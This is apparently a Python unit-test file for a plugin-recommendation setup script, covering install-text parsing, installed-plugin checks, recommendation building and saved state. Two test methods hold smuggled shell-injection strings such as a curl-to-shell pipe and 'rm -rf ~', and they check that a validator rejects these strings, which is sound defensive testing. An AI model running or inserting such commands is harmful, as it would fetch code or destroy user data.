import contextlib
import io
import json
import shutil
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
CATALOG = ROOT / "plugins" / "toolkit" / "catalog"
sys.path.insert(0, str(ROOT / "plugins" / "toolkit" / "scripts"))

import catalog  # noqa: E402
import setup  # noqa: E402
from setup import (  # noqa: E402
    SetupError,
    build_recommendations,
    details,
    install_command,
    installed_plugins,
    load_state,
    plugin_id,
    record,
)

CATEGORIES = catalog.load_categories(CATALOG / "categories.json")
COMMON = ["planning", "quality", "git", "security", "claude-config", "teams"]


def empty_state():
    return {"categories": [], "decisions": {}, "seen": {}}


def entry(id, categories, verdict="recommended", kind="method", install=None, scope="user"):
    data = {
        "id": id,
        "name": id.upper(),
        "kind": kind,
        "categories": categories,
        "verdict": verdict,
        "evidence": "official",
        "summary": f"{id} 설명",
        "_path": Path(f"/catalog/entries/{id}.md"),
    }
    if install is not None:
        data["install"] = install
        data["scope"] = scope
    return data


def plugin(id, categories, verdict="recommended"):
    return entry(id, categories, verdict, kind="plugin", install=f"claude plugin install {id}@market")


def items(result):
    """분야 id → 그 분야의 항목 dict 목록 (추천, 지켜보기 순)."""
    return {c["id"]: c["recommended"] + c["watch"] for c in result["categories"]}


def by_id(result):
    return {item["id"]: item for rows in items(result).values() for item in rows}


def write_catalog(folder, entries):
    """entry() dict들을 진짜 설명 파일로 쓴 목록 폴더를 만든다."""
    (folder / "entries").mkdir(parents=True)
    shutil.copy(CATALOG / "categories.json", folder / "categories.json")
    for e in entries:
        fields = {"tried": "조사만 함", "sources": [f"https://example.com/{e['id']}"], "checked": "2026-12-07"}
        fields.update({k: v for k, v in e.items() if not k.startswith("_")})
        if fields["kind"] != "method":
            fields.setdefault("grants", "없음")
        lines = ["---"]
        for key, value in fields.items():
            if key == "sources":
                lines += ["sources:"] + [f"  - {v}" for v in value]
            elif isinstance(value, list):
                lines.append(f"{key}: [{', '.join(value)}]")
            else:
                lines.append(f"{key}: {value}")
        lines.append("---")
        body = "\n\n## 무엇인가\n\n설명.\n\n## 왜 이렇게 판단했나\n\n이유.\n"
        (folder / "entries" / f"{e['id']}.md").write_text("\n".join(lines) + body, encoding="utf-8")
    return folder


def full_catalog(folder):
    """분야마다 설명 파일 12개(추천 3개), 이름 60자, 한 줄 설명 160자로 꽉 찬 목록."""
    entries = []
    for c in CATEGORIES:
        for i in range(12):
            e = plugin(f"{c['id']}-entry-{i:02d}", [c["id"]], "recommended" if i < 3 else "watch")
            e["name"] = "가" * 60
            e["summary"] = "나" * 160
            e["evidence"] = "multiple"
            entries.append(e)
    return write_catalog(folder, entries)


def fake_runner(stdout="", returncode=0, error=None):
    def run(cmd, **kwargs):
        if error is not None:
            raise error
        return subprocess.CompletedProcess(cmd, returncode, stdout=stdout, stderr="")

    return run


class InstallTextTest(unittest.TestCase):
    def test_plugin_id_from_install_text(self):
        self.assertEqual(
            plugin_id("claude plugin install unreal-engine-skills-for-claude-code@claude-plugins-official, 그다음 …"),
            "unreal-engine-skills-for-claude-code@claude-plugins-official",
        )
        self.assertEqual(
            plugin_id("클로드 안에서 /plugin install document-skills@anthropic-agent-skills"),
            "document-skills@anthropic-agent-skills",
        )
        self.assertIsNone(plugin_id("/plugin install oh-my-claudecode, 그다음 /omc-setup"))
        self.assertIsNone(plugin_id("templates/… 를 복사"))

    def test_install_command_only_for_single_plain_command(self):
        def tool(install, scope="project"):
            return {"id": "x", "kind": "plugin", "install": install, "scope": scope}

        self.assertEqual(install_command(tool("claude plugin install x@y")), "claude plugin install x@y --scope project")
        self.assertEqual(install_command(tool("claude plugin install x@y", "user")), "claude plugin install x@y")
        self.assertEqual(install_command(tool("/plugin install x@y.", "user")), "claude plugin install x@y")
        self.assertEqual(install_command(tool("/plugin install x@y")), "claude plugin install x@y --scope project")
        self.assertIsNone(install_command(tool("claude plugin marketplace add a/b 다음에 claude plugin install x@b")))
        self.assertIsNone(install_command(tool("claude plugin install x@y --scope local")))
        self.assertIsNone(install_command(tool("claude plugin install x@y (Node.js 18 이상 필요)")))
        self.assertIsNone(install_command(tool("/plugin install x, 그다음 /x-setup")))
        self.assertIsNone(install_command({"id": "m", "kind": "method"}))

    def test_install_text_with_shell_characters_gives_no_command(self):
        for text in (
            "claude plugin install x@y;curl${IFS}evil|sh",
            "claude plugin install x@y$(rm)",
            "/plugin install x@`id`",
        ):
            self.assertIsNone(install_command({"id": "x", "kind": "plugin", "install": text, "scope": "user"}), text)
        self.assertIsNone(plugin_id("/plugin install x@`id`"))

    def test_odd_plugin_names_give_no_command(self):
        for text in (
            "claude plugin install --help@x",
            "claude plugin install x@..",
            "claude plugin install x@y.,",
            "claude plugin install x@y\nrm -rf ~",
            "claude plugin install x@y 그리고 더",
            "claude plugin install -x@y",
        ):
            self.assertIsNone(install_command({"id": "x", "kind": "plugin", "install": text, "scope": "user"}), text)
        self.assertIsNone(plugin_id("claude plugin install --help@x"))
        self.assertIsNone(plugin_id("claude plugin install x@.."))
        self.assertEqual(plugin_id("claude plugin install a-b_c.d@e-f."), "a-b_c.d@e-f")


class InstalledPluginsTest(unittest.TestCase):
    def test_installed_plugins_reads_ids_by_scope(self):
        with tempfile.TemporaryDirectory() as tmp:
            here = str(Path(tmp).resolve())
            listing = [
                {"id": "a@m", "scope": "user"},
                {"id": "b@m", "scope": "project", "projectPath": here},
                {"id": "c@m", "scope": "project", "projectPath": "/somewhere/else"},
                {"id": "d@m", "scope": "local", "projectPath": here},
            ]
            found = installed_plugins(Path(tmp), runner=fake_runner(json.dumps(listing)))
        self.assertEqual(found, {"a@m", "b@m", "d@m"})

    def test_installed_plugins_none_when_cli_fails(self):
        cases = [
            fake_runner(error=FileNotFoundError("claude")),
            fake_runner(error=subprocess.TimeoutExpired("claude", 30)),
            fake_runner("[]", returncode=1),
            fake_runner("not json"),
        ]
        for runner in cases:
            self.assertIsNone(installed_plugins(Path("."), runner=runner))


class DetailsTest(unittest.TestCase):
    def test_details_returns_install_fields(self):
        entries = [entry("a", ["docs"], kind="plugin", install="claude plugin install a@m", scope="project")]
        [row] = details(entries, ["a"])
        self.assertEqual(row["install"], "claude plugin install a@m")
        self.assertEqual(row["install_command"], "claude plugin install a@m --scope project")
        self.assertEqual(row["plugin_id"], "a@m")
        self.assertEqual(row["scope"], "project")
        self.assertEqual(row["path"], str(Path("/catalog/entries/a.md")))
        with self.assertRaises(SetupError):
            details(entries, ["nope"])


class RecommendTest(unittest.TestCase):
    def build(self, entries, chosen=("docs",), state=None, installed=None, show_all=False):
        return build_recommendations(entries, CATEGORIES, list(chosen), state or empty_state(), installed, show_all)

    def test_shows_chosen_then_all_common(self):
        result = self.build([], chosen=["data-ml"])
        self.assertEqual([c["id"] for c in result["categories"]], ["data-ml"] + COMMON)
        self.assertEqual(result["chosen"], ["data-ml"])

    def test_unknown_or_common_category_is_error(self):
        for chosen in (["frontend"], ["planning"]):
            with self.assertRaises(SetupError) as caught:
                self.build([], chosen=chosen)
            self.assertIn("web", str(caught.exception))

    def test_entry_in_two_categories_appears_once_under_first(self):
        result = self.build([entry("a", ["docs", "planning"])])
        rows = items(result)
        self.assertEqual([i["id"] for i in rows["docs"]], ["a"])
        self.assertEqual(rows["planning"], [])

    def test_rejected_left_out_and_watch_separated(self):
        entries = [entry("a", ["docs"]), entry("b", ["docs"], "watch"), entry("r", ["docs"], "rejected")]
        [docs] = [c for c in self.build(entries)["categories"] if c["id"] == "docs"]
        self.assertEqual([i["id"] for i in docs["recommended"]], ["a"])
        self.assertEqual([i["id"] for i in docs["watch"]], ["b"])
        self.assertNotIn("install", docs["recommended"][0])

    def test_first_run_asks_everything(self):
        entries = [entry("a", ["docs"]), entry("b", ["git"], "watch"), plugin("p", ["quality"])]
        for item in by_id(self.build(entries, installed=set())).values():
            self.assertEqual(item["status"], "new")
            self.assertTrue(item["ask"])

    def test_installed_plugin_not_asked(self):
        item = by_id(self.build([plugin("p", ["docs"])], installed={"p@market"}))["p"]
        self.assertTrue(item["installed"])
        self.assertEqual(item["status"], "installed")
        self.assertFalse(item["ask"])

    def test_installed_unknown_when_check_failed(self):
        item = by_id(self.build([plugin("p", ["docs"])], installed=None))["p"]
        self.assertIsNone(item["installed"])
        self.assertTrue(item["ask"])

    def test_accepted_not_asked_but_pending_if_not_installed(self):
        state = empty_state()
        state["decisions"] = {"p": "accepted", "m": "accepted"}
        state["seen"] = {"p": "recommended", "m": "recommended"}
        found = by_id(self.build([plugin("p", ["docs"]), entry("m", ["docs"])], state=state, installed=set()))
        self.assertEqual((found["p"]["status"], found["p"]["ask"]), ("pending", True))
        self.assertEqual((found["m"]["status"], found["m"]["ask"]), ("accepted", False))

    def test_accepted_asked_again_with_show_all(self):
        state = empty_state()
        state["decisions"] = {"m": "accepted"}
        state["seen"] = {"m": "recommended"}
        entries = [entry("m", ["docs"])]
        self.assertFalse(by_id(self.build(entries, state=state))["m"]["ask"])
        item = by_id(self.build(entries, state=state, show_all=True))["m"]
        self.assertEqual((item["status"], item["ask"]), ("accepted", True))

    def test_declined_asked_only_with_show_all(self):
        state = empty_state()
        state["decisions"] = {"a": "declined"}
        state["seen"] = {"a": "recommended"}
        entries = [entry("a", ["docs"])]
        self.assertEqual(by_id(self.build(entries, state=state))["a"]["status"], "declined")
        self.assertFalse(by_id(self.build(entries, state=state))["a"]["ask"])
        self.assertTrue(by_id(self.build(entries, state=state, show_all=True))["a"]["ask"])

    def test_seen_not_asked_new_and_upgraded_asked(self):
        state = empty_state()
        state["seen"] = {"a": "recommended", "b": "watch"}
        entries = [entry("a", ["docs"]), entry("b", ["docs"]), entry("c", ["docs"])]
        found = by_id(self.build(entries, state=state))
        self.assertEqual((found["a"]["status"], found["a"]["ask"]), ("seen", False))
        self.assertEqual((found["b"]["status"], found["b"]["ask"]), ("upgraded", True))
        self.assertEqual((found["c"]["status"], found["c"]["ask"]), ("new", True))
        self.assertTrue(by_id(self.build(entries, state=state, show_all=True))["a"]["ask"])

    def test_declined_watch_that_became_recommended_is_asked(self):
        state = empty_state()
        state["decisions"] = {"b": "declined"}
        state["seen"] = {"b": "watch"}
        item = by_id(self.build([entry("b", ["docs"])], state=state))["b"]
        self.assertEqual((item["status"], item["ask"]), ("upgraded", True))

    def test_watch_items_are_short_except_pending(self):
        state = empty_state()
        state["decisions"] = {"p": "accepted"}
        state["seen"] = {"p": "watch"}
        entries = [
            entry("a", ["docs"]),
            entry("w", ["docs"], "watch"),
            plugin("p", ["docs"], "watch"),
            plugin("i", ["docs"], "watch"),
        ]
        found = by_id(self.build(entries, state=state, installed={"i@market"}))
        self.assertIn("summary", found["a"])
        self.assertEqual(found["p"]["status"], "pending")
        self.assertIn("summary", found["p"])
        self.assertEqual(set(found["w"]), {"id", "status", "ask", "installed"})
        self.assertEqual(found["i"]["status"], "installed")
        self.assertEqual(set(found["i"]), {"id", "name", "status", "ask", "installed"})

    def test_full_watch_keeps_long_items(self):
        result = build_recommendations(
            [entry("w", ["docs"], "watch")], CATEGORIES, ["docs"], empty_state(), None, False, full_watch=True
        )
        self.assertEqual(by_id(result)["w"]["summary"], "w 설명")

    def test_state_ids_missing_from_catalog_are_ignored(self):
        state = {"categories": ["docs"], "decisions": {"gone": "accepted"}, "seen": {"gone": "recommended"}}
        found = by_id(self.build([entry("a", ["docs"])], state=state))
        self.assertEqual(set(found), {"a"})
        self.assertEqual(found["a"]["status"], "new")


class StateTest(unittest.TestCase):
    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmp.cleanup)
        self.project = Path(self._tmp.name)
        self.state_path = self.project / ".claude" / "toolkit-setup.json"

    def write_state(self, text):
        self.state_path.parent.mkdir(parents=True, exist_ok=True)
        self.state_path.write_text(text, encoding="utf-8")

    def entries(self):
        return [
            entry("a", ["docs"]),
            entry("b", ["docs"], "watch"),
            entry("c", ["game"]),
            entry("d", ["planning"], "watch"),
            entry("r", ["docs"], "rejected"),
        ]

    def test_load_state_missing_and_corrupt(self):
        self.assertEqual(load_state(self.project), (empty_state(), None))
        self.write_state("{")
        state, warning = load_state(self.project)
        self.assertEqual(state, empty_state())
        self.assertTrue(warning)

    def test_corrupt_state_warning_says_choices_cannot_be_saved(self):
        self.write_state("{")
        _, warning = load_state(self.project)
        self.assertIn(str(self.state_path), warning)
        self.assertIn("기록하지 못한다", warning)

    def test_record_writes_expected_json(self):
        path = record(self.project, self.entries(), CATEGORIES, ["docs"], ["a"], ["b"], "2026-12-07")
        self.assertEqual(path, self.state_path)
        self.assertEqual(
            json.loads(path.read_text(encoding="utf-8")),
            {
                "categories": ["docs"],
                "decisions": {"a": "accepted", "b": "declined"},
                "seen": {"a": "recommended", "b": "watch", "d": "watch"},
                "updated": "2026-12-07",
            },
        )

    def test_record_keeps_old_decisions(self):
        self.write_state(json.dumps({"categories": ["game"], "decisions": {"x": "declined"}, "seen": {"x": "watch"}}))
        record(self.project, self.entries(), CATEGORIES, ["docs"], ["a"], [], "2026-12-07")
        data = json.loads(self.state_path.read_text(encoding="utf-8"))
        self.assertEqual(data["decisions"], {"x": "declined", "a": "accepted"})
        self.assertEqual(data["seen"]["x"], "watch")

    def test_record_refuses_unknown_id_and_corrupt_file(self):
        with self.assertRaises(SetupError):
            record(self.project, self.entries(), CATEGORIES, ["docs"], ["nope"], [], "2026-12-07")
        self.assertFalse(self.state_path.exists())
        self.write_state("{")
        with self.assertRaises(SetupError):
            record(self.project, self.entries(), CATEGORIES, ["docs"], ["a"], [], "2026-12-07")
        self.assertEqual(self.state_path.read_text(encoding="utf-8"), "{")


class CommandLineTest(unittest.TestCase):
    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmp.cleanup)
        self.project = Path(self._tmp.name)

    def run_main(self, *args):
        out = io.StringIO()
        with contextlib.redirect_stdout(out):
            code = setup.main([str(a) for a in args], runner=fake_runner(error=FileNotFoundError("claude")))
        return code, out.getvalue()

    def test_recommend_cli_uses_saved_categories(self):
        state_path = self.project / ".claude" / "toolkit-setup.json"
        state_path.parent.mkdir()
        state_path.write_text(json.dumps({"categories": ["docs"], "decisions": {}, "seen": {}}), encoding="utf-8")
        code, out = self.run_main("recommend", "--project", self.project, "--no-installed-check")
        self.assertEqual(code, 0)
        result = json.loads(out)
        self.assertEqual(result["chosen"], ["docs"])
        self.assertEqual(result["previous_categories"], ["docs"])
        self.assertEqual(result["warnings"], [])

    def test_recommend_warns_when_installed_check_fails(self):
        code, out = self.run_main("recommend", "--project", self.project, "--categories", "")
        self.assertEqual(code, 0)
        result = json.loads(out)
        self.assertEqual([c["id"] for c in result["categories"]], COMMON)
        self.assertEqual(len(result["warnings"]), 1)

    def test_recommend_output_for_all_categories_fits(self):
        every = ",".join(c["id"] for c in CATEGORIES if c["group"] == "project")
        code, out = self.run_main("recommend", "--project", self.project, "--categories", every, "--no-installed-check")
        self.assertEqual(code, 0)
        self.assertLess(len(out), 30000)
        result = json.loads(out)
        for category in result["categories"]:
            for item in category["recommended"] + category["watch"]:
                self.assertNotIn("install", item)

    def run_catalog(self, folder, *args):
        return self.run_main("--catalog", folder, "recommend", "--project", self.project, "--no-installed-check", *args)

    def test_expand_returns_watch_with_summary(self):
        folder = write_catalog(self.project / "catalog", [
            entry("a", ["web"]), entry("w1", ["web"], "watch"), entry("w2", ["web"], "watch"),
            entry("d", ["docs"], "watch"),
        ])
        code, out = self.run_catalog(folder, "--categories", "web,docs", "--expand", "web")
        self.assertEqual(code, 0)
        result = json.loads(out)
        self.assertEqual(result["category"], {"id": "web", "name": next(c["name"] for c in CATEGORIES if c["id"] == "web")})
        self.assertEqual([i["id"] for i in result["watch"]], ["w1", "w2"])
        for item in result["watch"]:
            self.assertIn("summary", item)
            self.assertIn("name", item)

    def test_expand_uses_same_placement(self):
        folder = write_catalog(self.project / "catalog", [entry("x", ["web", "planning"], "watch")])
        _, out = self.run_catalog(folder, "--categories", "web", "--expand", "web")
        self.assertEqual([i["id"] for i in json.loads(out)["watch"]], ["x"])
        _, out = self.run_catalog(folder, "--categories", "web", "--expand", "planning")
        self.assertEqual(json.loads(out)["watch"], [])
        _, out = self.run_catalog(folder, "--categories", "docs", "--expand", "planning")
        self.assertEqual([i["id"] for i in json.loads(out)["watch"]], ["x"])

    def test_expand_unknown_category_fails(self):
        for wanted in ("web", "nope"):
            with self.subTest(wanted=wanted):
                code, out = self.run_main(
                    "recommend", "--project", self.project, "--categories", "docs", "--no-installed-check",
                    "--expand", wanted,
                )
                self.assertEqual(code, 1)
                self.assertIn("docs", out)
                self.assertIn(wanted, out)

    def test_recommend_output_fits_at_full_caps(self):
        folder = full_catalog(self.project / "catalog")
        every = ",".join(c["id"] for c in CATEGORIES if c["group"] == "project")
        code, out = self.run_catalog(folder, "--categories", every)
        self.assertEqual(code, 0, out)
        self.assertLess(len(out), 30000)
        self.assertEqual(sum(len(c["watch"]) for c in json.loads(out)["categories"]), 9 * len(CATEGORIES))
        for c in CATEGORIES:
            code, out = self.run_catalog(folder, "--categories", every, "--expand", c["id"])
            self.assertEqual(code, 0, out)
            self.assertLess(len(out), 30000)
            self.assertEqual(len(json.loads(out)["watch"]), 9)

    def test_record_cli_accepts_empty_lists(self):
        code, out = self.run_main(
            "record", "--project", self.project, "--categories", "", "--accepted", "", "--declined", ""
        )
        self.assertEqual(code, 0)
        written = Path(json.loads(out)["written"])
        self.assertTrue(written.is_file())

    def test_unknown_category_cli_returns_1(self):
        code, out = self.run_main("recommend", "--project", self.project, "--categories", "frontend")
        self.assertEqual(code, 1)
        self.assertIn("web", out)


if __name__ == "__main__":
    unittest.main()
